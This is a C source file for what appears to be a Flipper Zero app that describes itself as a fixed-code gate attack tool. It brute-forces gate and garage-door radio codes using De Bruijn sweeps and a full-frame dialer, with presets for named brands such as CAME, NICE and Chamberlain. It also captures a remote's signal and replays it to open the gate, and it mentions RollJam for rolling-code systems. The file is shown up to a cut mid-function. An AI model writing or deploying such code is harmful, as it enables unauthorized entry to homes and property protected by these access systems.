/**
 * Gate Brute-Force — fixed-code OOK attack tool. Two engines:
 *
 *  - De Bruijn sweep: every N-symbol code presented with ~N times fewer symbols
 *    than naive dialing. Only defeats frame-less sliding-window receivers with
 *    simple PWM / PT2262 symbols (CAME, NICE FLO, Holtek HT12, Ansonic, Linear,
 *    FAAC TM, Princeton).
 *  - Frame dialer: enumerates the whole code space and sends each candidate as
 *    a complete, correctly-framed packet (built by gate_frame, reversed from the
 *    in-tree encoder). Handles framed systems the sweep cannot — Chamberlain /
 *    Liftmaster Security+ v1 (2^7..2^9, ~1-2 min).
 *
 * Fixed-code only: useless against rolling-code gates (KeeLoq / Somfy / BFT
 * Mitto / Nice FloR-S / CAME Atomo / FAAC SLH) by design.
 */
#include "gate_debruijn_tx.h"
#include "gate_dialer_tx.h"
#include "gate_frame.h"
#include "gate_waveform.h"
#include "gate_analyze.h"
#include "debruijn.h"
#include "radio_device_loader.h"

#include <furi.h>
#include <furi_hal.h>
#include <furi_hal_subghz.h>
#include <gui/gui.h>
#include <gui/view_dispatcher.h>
#include <gui/view.h>
#include <gui/elements.h>
#include <gui/modules/variable_item_list.h>
#include <notification/notification_messages.h>

#include <lib/subghz/receiver.h>
#include <lib/subghz/transmitter.h>
#include <lib/subghz/environment.h>
#include <lib/subghz/subghz_worker.h>
#include <lib/subghz/types.h>
#include <lib/subghz/protocols/base.h>
#include <lib/subghz/protocols/protocol_items.h>
#include <flipper_format/flipper_format.h>

extern const uint8_t subghz_device_cc1101_preset_ook_650khz_async_regs[];

#define RX_BUF_PULSES 4096u
#define RX_LISTEN_MS 6000u

#define TAG "GateDebruijn"

typedef enum {
    ViewConfig = 0,
    ViewTx = 1,
    ViewAnalyze = 2,
} ViewId;

/* ---- config option tables ---- */
static const uint32_t FREQS[] =
    {433920000, 300000000, 310000000, 315000000, 390000000, 868350000};
static const char* const FREQ_LABELS[] =
    {"433.92", "300.00", "310.00", "315.00", "390.00", "868.35"};
#define FREQ_COUNT (sizeof(FREQS) / sizeof(FREQS[0]))

/* encoding+alphabet combined selector */
static const char* const ENC_LABELS[] = {"PWM bin", "PT 0/1", "PT 0/1/F"};
#define ENC_COUNT (sizeof(ENC_LABELS) / sizeof(ENC_LABELS[0]))
static GateEncoding enc_encoding(uint8_t i) {
    return (i == 0) ? GateEncPwm : GateEncPt2262;
}
static uint8_t enc_k(uint8_t i) {
    return (i == 2) ? 3 : 2;
}

#define N_MIN 4u
#define N_MAX 16u
#define N_COUNT (N_MAX - N_MIN + 1u)

static const uint32_t TES_SHORT[] =
    {200, 250, 300, 320, 350, 385, 390, 400, 430, 500, 555, 700, 1000};
static const char* const TES_SHORT_LBL[] =
    {"200", "250", "300", "320", "350", "385", "390", "400", "430", "500", "555", "700", "1000"};
#define TES_SHORT_COUNT (sizeof(TES_SHORT) / sizeof(TES_SHORT[0]))

static const uint32_t TES_LONG[] =
    {500, 640, 700, 800, 870, 1000, 1100, 1111, 1170, 1400, 1500, 2000, 2695, 3000};
static const char* const TES_LONG_LBL[] =
    {"500", "640", "700", "800", "870", "1000", "1100", "1111", "1170", "1400", "1500", "2000", "2695", "3000"};
#define TES_LONG_COUNT (sizeof(TES_LONG) / sizeof(TES_LONG[0]))

static const uint16_t PASSES[] = {1, 2, 3, 5, 10};
static const char* const PASS_LABELS[] = {"1", "2", "3", "5", "10"};
#define PASS_COUNT (sizeof(PASSES) / sizeof(PASSES[0]))

/* ---- manufacturer presets (fixed-code, De-Bruijn-feasible N<=16 only) ----
 * te/bit values taken from the in-tree decoders (lib/subghz/protocols). */
typedef struct {
    const char* name;
    uint32_t freq;
    uint8_t enc_idx; /* index into ENC_LABELS (sweep only) */
    uint8_t n; /* sweep: De Bruijn code length. dial: code bit-width (nbits). */
    uint32_t te_short;
    uint32_t te_long;
    uint8_t mode; /* 0 = De Bruijn sweep, 1 = frame dialer */
    uint8_t dial_kind; /* GateFrameKind, dial mode only */
} Preset;

#define PMODE_SWEEP 0u
#define PMODE_DIAL  1u

static const Preset PRESETS[] = {
    {"Custom", 433920000, 0, 12, 350, 700, PMODE_SWEEP, 0}, /* index 0 = no override */
    /* --- De Bruijn sweep (frame-less PWM / PT2262 receivers) --- */
    {"CAME 12", 433920000, 0, 12, 320, 640, PMODE_SWEEP, 0},
    {"NICE FLO 12", 433920000, 0, 12, 700, 1400, PMODE_SWEEP, 0},
    {"Holtek HT12", 433920000, 0, 12, 320, 640, PMODE_SWEEP, 0},
    {"Ansonic 12", 433920000, 0, 12, 555, 1111, PMODE_SWEEP, 0},
    {"Linear 10 300", 300000000, 0, 10, 500, 1500, PMODE_SWEEP, 0},
    {"Linear 10 310", 310000000, 0, 10, 500, 1500, PMODE_SWEEP, 0},
    {"Linear D3 8", 310000000, 0, 8, 500, 2000, PMODE_SWEEP, 0},
    {"PT2262 10 /F", 433920000, 2, 10, 390, 1170, PMODE_SWEEP, 0},
    {"FAAC TM 12", 433920000, 0, 12, 400, 800, PMODE_SWEEP, 0},
    {"CAME-fast 12", 433920000, 0, 12, 250, 500, PMODE_SWEEP, 0},
    /* --- frame dialer (framed receivers the sweep cannot defeat) --- */
    {"Chamberln 9 390", 390000000, 0, 9, 1000, 3000, PMODE_DIAL, GateFrameChamberlain},
    {"Chamberln 8 390", 390000000, 0, 8, 1000, 3000, PMODE_DIAL, GateFrameChamberlain},
    {"Chamberln 7 390", 390000000, 0, 7, 1000, 3000, PMODE_DIAL, GateFrameChamberlain},
    {"Chamberln 9 315", 315000000, 0, 9, 1000, 3000, PMODE_DIAL, GateFrameChamberlain},
    /* --- DIP-switch brute (framed + repeated; defeats real PT2262/HT12
     *     receivers the frame-less sweep cannot latch). enc 2 = tri-state
     *     (3^N), enc 0 = binary (2^N). N = DIP positions. --- */
    {"PT2262 DIP 8 /F", 433920000, 2, 8, 390, 1170, PMODE_DIAL, GateFrameDip},
    {"PT2262 DIP 10 /F", 433920000, 2, 10, 390, 1170, PMODE_DIAL, GateFrameDip},
    {"PT2262 DIP 8 /F 390", 390000000, 2, 8, 390, 1170, PMODE_DIAL, GateFrameDip},
    {"HT12 DIP 8 bin", 433920000, 0, 8, 320, 640, PMODE_DIAL, GateFrameDip},
};
#define PRESET_COUNT (sizeof(PRESETS) / sizeof(PRESETS[0]))

#define ITEM_ANALYZE_INDEX 7u
#define ITEM_START_INDEX 8u

typedef struct {
    float progress;
    uint16_t pass;
    uint16_t passes;
    uint32_t codes;
    uint32_t freq;
    uint8_t k;
    uint8_t n;
    uint32_t airtime_ms;
    bool done;
    bool error;
    bool is_dialer;
    char err[48];
} TxModel;

typedef enum {
    AnPhaseListening = 0,
    AnPhaseResult = 1,
    AnPhaseError = 2,
} AnPhase;

typedef enum {
    AnFixed = 0,
    AnRolling = 1,
    AnFixedUnconfirmed = 2,
} AnStatus;

typedef struct {
    AnPhase phase;
    uint32_t freq;
    uint32_t pulses;
    uint32_t te_short;
    uint32_t te_long;
    uint8_t n;
    AnStatus status;
    char code[20];
    bool tristate; /* looks like PT2262 tri-state -> offer DIP brute */
    uint8_t npos; /* DIP positions when tri-state */
    char proto[28]; /* decoded protocol name */
    bool decoded; /* a registry protocol recognized the frame */
    bool rolling; /* decoder says rolling */
} AnModel;

typedef struct {
    Gui* gui;
    ViewDispatcher* vd;
    VariableItemList* config;
    View* tx_view;
    View* an_view;
    NotificationApp* notif;
    FuriTimer* timer;
    FuriTimer* an_timer;
    GateDebruijnTx* tx;
    GateDialerTx* dialer;
    bool is_dialer; /* selected preset uses the frame dialer */
    uint8_t dial_nbits;
    uint8_t dial_kind;

    /* RX capture */
    GatePulse* rxbuf;
    volatile size_t rxlen;
    bool rx_running;
    const SubGhzDevice* rx_device; /* selected radio (external if present) */
    uint32_t rx_elapsed_ms;
    /* inferred timings to hand to the sweeper after a fixed result */
    uint32_t found_te_short;
    uint32_t found_te_long;
    uint8_t found_n;
    bool found_valid;
    bool found_tristate; /* decoded frame looks like PT2262 tri-state */
    uint8_t found_npos; /* DIP positions when tri-state */

    /* full-registry decode running alongside the raw pulse capture */
    SubGhzEnvironment* an_env;
    SubGhzReceiver* an_rx;
    SubGhzWorker* an_worker;
    FlipperFormat* found_fff; /* replayable capture of a decoded fixed frame */
    char found_proto[32]; /* decoded protocol name, "" if none */
    bool found_decoded; /* a registry protocol recognized the frame */
    bool found_rolling_decoded; /* decoder says the frame is a rolling code */

    /* item handles, for preset application */
    VariableItem* it_freq;
    VariableItem* it_enc;
    VariableItem* it_n;
    VariableItem* it_tes;
    VariableItem* it_tel;

    uint8_t preset_idx;
    uint8_t freq_idx;
    uint8_t enc_idx;
    uint8_t n_idx; /* N = N_MIN + n_idx */
    uint8_t tes_idx;
    uint8_t tel_idx;
    uint8_t passes_idx;
} App;

static uint8_t idx_of_u32(const uint32_t* arr, uint8_t count, uint32_t v) {
    for(uint8_t i = 0; i < count; i++)
        if(arr[i] == v) return i;
    return 0;
}

static void set_n_text(VariableItem* item, uint8_t n_idx) {
    char buf[8];
    snprintf(buf, sizeof(buf), "%u", (unsigned)(N_MIN + n_idx));
    variable_item_set_current_value_text(item, buf);
}

/* Tri-state (k=3) blows past GATE_DEBRUIJN_MAX_SYMBOLS beyond N=10
 * (3^11 = 177k > 70k), so clamp the selected N when F-encoding is active. */
#define DEBRUIJN_K3_N_MAX 10u
static void clamp_n_for_enc(App* app) {
    if(enc_k(app->enc_idx) == 3u && (uint8_t)(N_MIN + app->n_idx) > DEBRUIJN_K3_N_MAX) {
        app->n_idx = (uint8_t)(DEBRUIJN_K3_N_MAX - N_MIN);
        if(app->it_n) {
            variable_item_set_current_value_index(app->it_n, app->n_idx);
            set_n_text(app->it_n, app->n_idx);
        }
    }
}

static uint8_t nearest_idx(const uint32_t* arr, uint8_t count, uint32_t v) {
    uint8_t best = 0;
    uint32_t bestd = UINT32_MAX;
    for(uint8_t i = 0; i < count; i++) {
        uint32_t d = (arr[i] > v) ? (arr[i] - v) : (v - arr[i]);
        if(d < bestd) {
            bestd = d;
            best = i;
        }
    }
    return best;
}

/* Push app->*_idx selections into the on-screen config items. */
static void refresh_config_items(App* app) {
    variable_item_set_current_value_index(app->it_freq, app->freq_idx);
    variable_item_set_current_value_text(app->it_freq, FREQ_LABELS[app->freq_idx]);
    variable_item_set_current_value_index(app->it_enc, app->enc_idx);
    variable_item_set_current_value_text(app->it_enc, ENC_LABELS[app->enc_idx]);
    variable_item_set_current_value_index(app->it_n, app->n_idx);
    set_n_text(app->it_n, app->n_idx);
    variable_item_set_current_value_index(app->it_tes, app->tes_idx);
    variable_item_set_current_value_text(app->it_tes, TES_SHORT_LBL[app->tes_idx]);
    variable_item_set_current_value_index(app->it_tel, app->tel_idx);
    variable_item_set_current_value_text(app->it_tel, TES_LONG_LBL[app->tel_idx]);
}

/* ---------- config change callbacks ---------- */
static void cfg_preset_cb(VariableItem* item) {
    App* app = variable_item_get_context(item);
    uint8_t i = variable_item_get_current_value_index(item);
    app->preset_idx = i;
    variable_item_set_current_value_text(item, PRESETS[i].name);
    if(i == 0) { /* Custom: manual sweep, keep the other fields as-is */
        app->is_dialer = false;
        return;
    }

    const Preset* p = &PRESETS[i];
    app->freq_idx = idx_of_u32(FREQS, FREQ_COUNT, p->freq);
    app->enc_idx = p->enc_idx;
    app->n_idx = (uint8_t)(p->n - N_MIN);
    app->tes_idx = idx_of_u32(TES_SHORT, TES_SHORT_COUNT, p->te_short);
    app->tel_idx = idx_of_u32(TES_LONG, TES_LONG_COUNT, p->te_long);
    app->is_dialer = (p->mode == PMODE_DIAL);
    app->dial_nbits = p->n;
    app->dial_kind = p->dial_kind;
    refresh_config_items(app);
}
static void cfg_freq_cb(VariableItem* item) {
    App* app = variable_item_get_context(item);
    app->freq_idx = variable_item_get_current_value_index(item);
    variable_item_set_current_value_text(item, FREQ_LABELS[app->freq_idx]);
}
static void cfg_enc_cb(VariableItem* item) {
    App* app = variable_item_get_context(item);
    app->enc_idx = variable_item_get_current_value_index(item);
    variable_item_set_current_value_text(item, ENC_LABELS[app->enc_idx]);
    clamp_n_for_enc(app);
}
static void cfg_n_cb(VariableItem* item) {
    App* app = variable_item_get_context(item);
    app->n_idx = variable_item_get_current_value_index(item);
    set_n_text(item, app->n_idx);
    clamp_n_for_enc(app);
}
static void cfg_tes_cb(VariableItem* item) {
    App* app = variable_item_get_context(item);
    app->tes_idx = variable_item_get_current_value_index(item);
    variable_item_set_current_value_text(item, TES_SHORT_LBL[app->tes_idx]);
}
static void cfg_tel_cb(VariableItem* item) {
    App* app = variable_item_get_context(item);
    app->tel_idx = variable_item_get_current_value_index(item);
    variable_item_set_current_value_text(item, TES_LONG_LBL[app->tel_idx]);
}
static void cfg_passes_cb(VariableItem* item) {
    App* app = variable_item_get_context(item);
    app->passes_idx = variable_item_get_current_value_index(item);
    variable_item_set_current_value_text(item, PASS_LABELS[app->passes_idx]);
}

/* ---- TX lifecycle dispatch: route to the De Bruijn or dialer engine ---- */
static void txl_free(App* app) {
    if(app->tx) {
        gate_debruijn_tx_free(app->tx);
        app->tx = NULL;
    }
    if(app->dialer) {
        gate_dialer_tx_free(app->dialer);
        app->dialer = NULL;
    }
}
static bool txl_active(App* app) {
    return app->tx || app->dialer;
}
static void txl_stop(App* app) {
    if(app->tx) gate_debruijn_tx_stop(app->tx);
    if(app->dialer) gate_dialer_tx_stop(app->dialer);
}
static float txl_progress(App* app) {
    return app->is_dialer ? gate_dialer_tx_progress(app->dialer) :
                            gate_debruijn_tx_progress(app->tx);
}
static uint16_t txl_pass(App* app) {
    return app->is_dialer ? gate_dialer_tx_current_pass(app->dialer) :
                            gate_debruijn_tx_current_pass(app->tx);
}
static bool txl_complete(App* app) {
    return app->is_dialer ? gate_dialer_tx_is_complete(app->dialer) :
                            gate_debruijn_tx_is_complete(app->tx);
}

/* ---------- transmit view ---------- */
static void tx_draw_cb(Canvas* canvas, void* model) {
    TxModel* m = model;
    canvas_clear(canvas);
    canvas_set_font(canvas, FontPrimary);
    canvas_draw_str(canvas, 2, 10, m->is_dialer ? "Gate Dialer" : "Gate De Bruijn");
    canvas_set_font(canvas, FontSecondary);

    if(m->error) {
        canvas_draw_str(canvas, 2, 24, "Error:");
        elements_multiline_text_aligned(canvas, 2, 34, AlignLeft, AlignTop, m->err);
        canvas_draw_str(canvas, 2, 62, "Back to return");
        return;
    }

    char line[40];
    snprintf(
        line,
        sizeof(line),
        "%lu.%02lu MHz %s N=%u",
        (unsigned long)(m->freq / 1000000UL),
        (unsigned long)((m->freq % 1000000UL) / 10000UL),
        m->is_dialer ? "Chamb" : (m->k == 2 ? "bin" : "tri"),
        (unsigned)m->n);
    canvas_draw_str(canvas, 2, 22, line);

    snprintf(
        line,
        sizeof(line),
        "%lu codes  ~%lums",
        (unsigned long)m->codes,
        (unsigned long)m->airtime_ms);
    canvas_draw_str(canvas, 2, 33, line);

    snprintf(line, sizeof(line), "pass %u/%u", (unsigned)m->pass, (unsigned)m->passes);
    canvas_draw_str(canvas, 2, 44, line);

    elements_progress_bar(canvas, 2, 48, 124, m->progress);

    canvas_draw_str(canvas, 2, 62, m->done ? "Done - Back to exit" : "TX... Back to stop");
}

static void tx_timer_cb(void* ctx) {
    App* app = ctx;
    if(!txl_active(app)) return;

    float progress = txl_progress(app);
    uint16_t pass = txl_pass(app);
    bool complete = txl_complete(app);

    if(complete) {
        txl_stop(app);
        furi_timer_stop(app->timer);
        notification_message(app->notif, &sequence_success);
        progress = 1.0f;
    }

    with_view_model(
        app->tx_view,
        TxModel * m,
        {
            m->progress = progress;
            m->pass = pass;
            if(complete) m->done = true;
        },
        true);
}

static bool tx_input_cb(InputEvent* event, void* ctx) {
    App* app = ctx;
    if(event->type == InputTypeShort && event->key == InputKeyBack) {
        furi_timer_stop(app->timer);
        txl_stop(app);
        notification_message(app->notif, &sequence_reset_rgb);
        view_dispatcher_switch_to_view(app->vd, ViewConfig);
        return true;
    }
    return false;
}

static void start_dialer(App* app);

static void start_transmission(App* app) {
    txl_free(app);

    if(app->is_dialer) {
        start_dialer(app);
        return;
    }

    GateDebruijnTxConfig cfg = {
        .frequency = FREQS[app->freq_idx],
        .encoding = enc_encoding(app->enc_idx),
        .k = enc_k(app->enc_idx),
        .n = (uint8_t)(N_MIN + app->n_idx),
        .te_short_us = TES_SHORT[app->tes_idx],
        .te_long_us = TES_LONG[app->tel_idx],
        .passes = PASSES[app->passes_idx],
    };

    app->tx = gate_debruijn_tx_alloc(&cfg);

    bool error = false;
    char err[48] = {0};
    uint32_t codes = 0, airtime = 0;
    if(!app->tx) {
        error = true;
        snprintf(err, sizeof(err), "Seq too large or\nbad params (%s N=%u)", ENC_LABELS[app->enc_idx], cfg.n);
    } else {
        codes = (uint32_t)gate_debruijn_tx_codes(app->tx);
        airtime = gate_debruijn_tx_airtime_ms(app->tx);
    }

    with_view_model(
        app->tx_view,
        TxModel * m,
        {
            m->progress = 0.0f;
            m->pass = 1;
            m->passes = cfg.passes;
            m->codes = codes;
            m->freq = cfg.frequency;
            m->k = cfg.k;
            m->n = cfg.n;
            m->airtime_ms = airtime;
            m->done = false;
            m->error = error;
            m->is_dialer = false;
            strncpy(m->err, err, sizeof(m->err) - 1);
            m->err[sizeof(m->err) - 1] = '\0';
        },
        true);

    view_dispatcher_switch_to_view(app->vd, ViewTx);
    if(error) return;

    if(!gate_debruijn_tx_start(app->tx)) {
        with_view_model(
            app->tx_view,
            TxModel * m,
            {
                m->error = true;
                strncpy(m->err, "TX failed / not\nallowed here", sizeof(m->err) - 1);
            },
            true);
        return;
    }
    notification_message(app->notif, &sequence_blink_start_magenta);
    furi_timer_start(app->timer, furi_ms_to_ticks(100));
}

static void start_dialer(App* app) {
    GateDialerTxConfig cfg = {
        .frequency = FREQS[app->freq_idx],
        .kind = (GateFrameKind)app->dial_kind,
        .nbits = app->dial_nbits,
        .repeats = 3, /* real remotes burst each frame ~3x */
        .passes = PASSES[app->passes_idx],
        /* DIP dialer reads the live encoding / N / te selectors */
        .enc = enc_encoding(app->enc_idx),
        .k = enc_k(app->enc_idx),
        .npos = (uint8_t)(N_MIN + app->n_idx),
        .te_short = TES_SHORT[app->tes_idx],
        .te_long = TES_LONG[app->tel_idx],
        .sync_mult = 0, /* default PT2262 word gap */
    };

    app->dialer = gate_dialer_tx_alloc(&cfg);

    bool error = false;
    char err[48] = {0};
    uint32_t codes = 0, airtime = 0;
    if(!app->dialer) {
        error = true;
        if(cfg.kind == GateFrameDip) {
            snprintf(
                err,
                sizeof(err),
                "DIP N=%u too big\nor bad params",
                (unsigned)cfg.npos);
        } else {
            snprintf(err, sizeof(err), "Bad dial params\n(nbits=%u)", (unsigned)cfg.nbits);
        }
    } else {
        codes = gate_dialer_tx_codes(app->dialer);
        airtime = gate_dialer_tx_airtime_ms(app->dialer);
    }

    with_view_model(
        app->tx_view,
        TxModel * m,
        {
            m->progress = 0.0f;
            m->pass = 1;
            m->passes = cfg.passes;
            m->codes = codes;
            m->freq = cfg.frequency;
            m->k = (cfg.kind == GateFrameDip) ? cfg.k : 2;
            m->n = (cfg.kind == GateFrameDip) ? cfg.npos : cfg.nbits;
            m->airtime_ms = airtime;
            m->done = false;
            m->error = error;
            m->is_dialer = true;
            strncpy(m->err, err, sizeof(m->err) - 1);
            m->err[sizeof(m->err) - 1] = '\0';
        },
        true);

    view_dispatcher_switch_to_view(app->vd, ViewTx);
    if(error) return;

    if(!gate_dialer_tx_start(app->dialer)) {
        with_view_model(
            app->tx_view,
            TxModel * m,
            {
                m->error = true;
                strncpy(m->err, "TX failed / not\nallowed here", sizeof(m->err) - 1);
            },
            true);
        return;
    }
    notification_message(app->notif, &sequence_blink_start_magenta);
    furi_timer_start(app->timer, furi_ms_to_ticks(100));
}

/* ---------- analyze (RX) ---------- */

/* Runs on the SubGhzWorker thread. The worker is stopped and joined before an_finish
 * reads these fields, so no lock is needed. Last recognized frame wins. */
static void an_decode_cb(SubGhzReceiver* receiver, SubGhzProtocolDecoderBase* base, void* ctx) {
    UNUSED(receiver);
    App* app = ctx;
    if(!base || !base->protocol || !base->protocol->name) return;

    bool rolling = (base->protocol->type == SubGhzProtocolTypeDynamic);

    /* keep a replayable copy of the exact frame we heard */
    FlipperFormat* fff = flipper_format_string_alloc();
    SubGhzRadioPreset preset = {
        .name = furi_string_alloc_set("AM650"),
        .frequency = FREQS[app->freq_idx],
        .data = NULL,
        .data_size = 0,
    };
    bool ok =
        (subghz_protocol_decoder_base_serialize(base, fff, &preset) == SubGhzProtocolStatusOk);
    furi_string_free(preset.name);
    if(!ok) {
        flipper_format_free(fff);
        return;
    }

    if(app->found_fff) flipper_format_free(app->found_fff);
    app->found_fff = fff;
    strncpy(app->found_proto, base->protocol->name, sizeof(app->found_proto) - 1);
    app->found_proto[sizeof(app->found_proto) - 1] = 0;
    app->found_rolling_decoded = rolling;
    app->found_decoded = true;
}

/* Re-transmit the exact frame we decoded - the fastest open for a fixed-code gate.
 * Blocks briefly in the input handler, like any one-shot TX; three bursts cover a
 * receiver that debounces. */
static void an_replay(App* app) {
    if(!app->found_fff) return;

    const SubGhzDevice* dev = radio_device_loader_set(NULL, SubGhzRadioDeviceTypeExternalCC1101);
    if(!dev) return;

    subghz_devices_reset(dev);
    subghz_devices_idle(dev);
    subghz_devices_load_preset(
        dev,
        FuriHalSubGhzPresetCustom,
        (uint8_t*)subghz_device_cc1101_preset_ook_650khz_async_regs);
    subghz_devices_set_frequency(dev, FREQS[app->freq_idx]);

    SubGhzEnvironment* env = subghz_environment_alloc();
    subghz_environment_set_protocol_registry(env, (void*)&subghz_protocol_registry);
    SubGhzTransmitter* tx = subghz_transmitter_alloc_init(env, app->found_proto);

    bool sent = false;
    if(tx && subghz_devices_set_tx(dev)) {
        notification_message(app->notif, &sequence_blink_start_magenta);
        for(uint8_t rep = 0; rep < 3; rep++) {
            flipper_format_rewind(app->found_fff);
            subghz_transmitter_deserialize(tx, app->found_fff);
            subghz_devices_start_async_tx(dev, subghz_transmitter_yield, tx);
            while(!subghz_devices_is_async_complete_tx(dev)) furi_delay_ms(2);
            subghz_devices_stop_async_tx(dev);
        }
        sent = true;
    }
    if(tx) {
        subghz_transmitter_stop(tx);
        subghz_transmitter_free(tx);
    }
    subghz_environment_free(env);
    subghz_devices_idle(dev);
    subghz_devices_sleep(dev);
    radio_device_loader_end(dev);
    notification_message(app->notif, &sequence_reset_rgb);

    with_view_model(
        app->an_view,
        AnModel * m,
        { snprintf(m->code, sizeof(m->code), "%s", sent ? "replayed x3" : "replay failed"); },
        true);
    if(sent) notification_message(app->notif, &sequence_success);
}

static void an_rx_cb(bool level, uint32_t duration, void* ctx) {
    App* app = ctx;
    size_t i = app->rxlen;
    if(i < RX_BUF_PULSES) {
        app->rxbuf[i].level = level;
        app->rxbuf[i].duration = duration;
        app->rxlen = i + 1;
    }
    /* fork the same edge stream into the full-registry decoder */
    if(app->an_worker) subghz_worker_rx_callback(level, duration, app->an_worker);
}

static void an_stop_rx(App* app) {
    if(!app->rx_running) return;
    subghz_devices_stop_async_rx(app->rx_device);
    if(app->an_worker) {
        subghz_worker_stop(app->an_worker);
        subghz_worker_free(app->an_worker);
        app->an_worker = NULL;
    }
    if(app->an_rx) {
        subghz_receiver_free(app->an_rx);
        app->an_rx = NULL;
    }
    if(app->an_env) {
        subghz_environment_free(app->an_env);
        app->an_env = NULL;
    }
    subghz_devices_idle(app->rx_device);
    subghz_devices_sleep(app->rx_device);
    radio_device_loader_end(app->rx_device);
    app->rx_device = NULL;
    app->rx_running = false;
}

static void an_finish(App* app) {
    furi_timer_stop(app->an_timer);
    an_stop_rx(app);

    size_t cnt = app->rxlen;
    GateAnalysis fr[3];
    int nf = 0;
    size_t start = 0;
    while(start < cnt && nf < 3) {
        if(!gate_analyze(&app->rxbuf[start], cnt - start, &fr[nf])) break;
        nf++;
        size_t adv = gate_next_frame_start(&app->rxbuf[start], cnt - start, 0);
        if(adv >= cnt - start) break;
        start += adv;
    }

    notification_message(app->notif, &sequence_reset_rgb);

    if(nf == 0) {
        app->found_valid = false;
        with_view_model(app->an_view, AnModel * m, { m->phase = AnPhaseError; }, true);
        return;
    }

    AnStatus status;
    if(nf >= 2) {
        bool all_equal = true;
        for(int i = 1; i < nf; i++)
            if(!gate_analysis_codes_equal(&fr[0], &fr[i])) all_equal = false;
        status = all_equal ? AnFixed : AnRolling;
    } else {
        status = AnFixedUnconfirmed;
    }

    /* hex of decoded bits, MSB first */
    char code[20];
    int pos = 0;
    for(uint8_t i = 0; i < fr[0].n && pos < (int)sizeof(code) - 1; i += 4) {
        uint8_t nib = 0;
        for(uint8_t j = 0; j < 4 && (i + j) < fr[0].n; j++) nib = (uint8_t)((nib << 1) | fr[0].symbols[i + j]);
        code[pos++] = "0123456789ABCDEF"[nib & 0x0F];
    }
    code[pos] = '\0';

    /* Tri-state classify: if the decoded highs pair into valid PT2262 trits
     * with at least one 'open' (F), recommend the DIP brute (k=3). */
    GateDipClassify dc = gate_frame_dip_classify(fr[0].symbols, fr[0].n);

    app->found_valid = (status != AnRolling);
    app->found_te_short = fr[0].te_short;
    app->found_te_long = fr[0].te_long;
    app->found_n = fr[0].n;
    app->found_tristate = dc.is_tristate;
    app->found_npos = dc.npos;

    /* when a registry protocol recognized the frame it is authoritative about fixed vs
     * rolling and hands us a name plus a replayable capture */
    if(app->found_decoded) {
        status = app->found_rolling_decoded ? AnRolling : AnFixed;
        app->found_valid = !app->found_rolling_decoded;
    }

    with_view_model(
        app->an_view,
        AnModel * m,
        {
            m->phase = AnPhaseResult;
            m->te_short = fr[0].te_short;
            m->te_long = fr[0].te_long;
            m->n = fr[0].n;
            m->status = status;
            m->tristate = dc.is_tristate;
            m->npos = dc.npos;
            m->decoded = app->found_decoded;
            m->rolling = app->found_rolling_decoded;
            strncpy(m->proto, app->found_proto, sizeof(m->proto) - 1);
            m->proto[sizeof(m->proto) - 1] = 0;
            strncpy(m->code, code, sizeof(m->code) - 1);
            m->code[sizeof(m->code) - 1] = '\0';
        },
        true);
    notification_message(app->notif, &sequence_success);
}

static void an_timer_cb(void* ctx) {
    App* app = ctx;
    app->rx_elapsed_ms += 200;
    uint32_t pulses = (uint32_t)app->rxlen;

    if(app->rxlen >= RX_BUF_PULSES || app->rx_elapsed_ms >= RX_LISTEN_MS) {
        an_finish(app);
        return;
    }
    with_view_model(app->an_view, AnModel * m, { m->pulses = pulses; }, true);
}

static void an_draw_cb(Canvas* canvas, void* model) {
    AnModel* m = model;
    canvas_clear(canvas);
    canvas_set_font(canvas, FontPrimary);
    canvas_draw_str(canvas, 2, 10, "Analyze (RX)");
    canvas_set_font(canvas, FontSecondary);

    char line[40];
    if(m->phase == AnPhaseListening) {
        snprintf(
            line,
            sizeof(line),
            "Listen %lu.%02lu MHz",
            (unsigned long)(m->freq / 1000000UL),
            (unsigned long)((m->freq % 1000000UL) / 10000UL));
        canvas_draw_str(canvas, 2, 22, line);
        canvas_draw_str(canvas, 2, 32, "PWM + PT2262 tri");
        canvas_draw_str(canvas, 2, 42, "Press remote 2-3x");
        snprintf(line, sizeof(line), "pulses: %lu", (unsigned long)m->pulses);
        canvas_draw_str(canvas, 2, 52, line);
        canvas_draw_str(canvas, 2, 62, "Back to cancel");
        return;
    }
    if(m->phase == AnPhaseError) {
        canvas_draw_str(canvas, 2, 28, "No fixed-code frame");
        canvas_draw_str(canvas, 2, 40, "heard (or rolling)");
        canvas_draw_str(canvas, 2, 62, "Back to return");
        return;
    }
    /* result */
    snprintf(line, sizeof(line), "te %lu/%lu N=%u", (unsigned long)m->te_short, (unsigned long)m->te_long, (unsigned)m->n);
    canvas_draw_str(canvas, 2, 24, line);
    const char* st = (m->status == AnFixed) ? "FIXED code" :
                     (m->status == AnRolling) ? "ROLLING" :
                                                "FIXED? (1 frame)";
    canvas_draw_str(canvas, 2, 36, st);
    if(m->decoded) {
        snprintf(line, sizeof(line), "%.20s", m->proto);
        canvas_draw_str(canvas, 2, 48, line);
    } else if(m->tristate) {
        snprintf(line, sizeof(line), "PT2262 tri %u DIP", (unsigned)m->npos);
        canvas_draw_str(canvas, 2, 48, line);
    } else {
        snprintf(line, sizeof(line), "code: %s", m->code);
        canvas_draw_str(canvas, 2, 48, line);
    }
    const char* hint;
    if(m->decoded && m->rolling)
        hint = "Rolling: RollJam/clone";
    else if(m->decoded)
        hint = "OK=REPLAY  Back";
    else if(m->status == AnRolling)
        hint = "Back to return";
    else if(m->tristate)
        hint = "OK=DIP brute  Back";
    else
        hint = "OK=load  Back=exit";
    canvas_draw_str(canvas, 2, 62, hint);
}

static bool an_input_cb(InputEvent* event, void* ctx) {
    App* app = ctx;
    if(event->type != InputTypeShort) return false;

    if(event->key == InputKeyBack) {
        furi_timer_stop(app->an_timer);
        an_stop_rx(app);
        view_dispatcher_switch_to_view(app->vd, ViewConfig);
        return true;
    }
    if(event->key == InputKeyOk && app->found_decoded && !app->found_rolling_decoded &&
       app->found_fff) {
        an_replay(app);
        return true;
    }
    if(event->key == InputKeyOk && app->found_valid) {
        app->tes_idx = nearest_idx(TES_SHORT, TES_SHORT_COUNT, app->found_te_short);
        app->tel_idx = nearest_idx(TES_LONG, TES_LONG_COUNT, app->found_te_long);
        if(app->found_tristate) {
            /* recommend the tri-state DIP brute (k=3) for the detected N */
            uint8_t n = app->found_npos;
            if(n < N_MIN) n = N_MIN;
            if(n > N_MAX) n = N_MAX;
            app->enc_idx = 2; /* PT 0/1/F */
            app->n_idx = (uint8_t)(n - N_MIN);
            app->is_dialer = true;
            app->dial_kind = GateFrameDip;
            app->dial_nbits = n;
        } else {
            /* binary fixed code: load into the PWM sweeper as before */
            uint8_t n = app->found_n;
            if(n < N_MIN) n = N_MIN;
            if(n > N_MAX) n = N_MAX;
            app->enc_idx = 0;
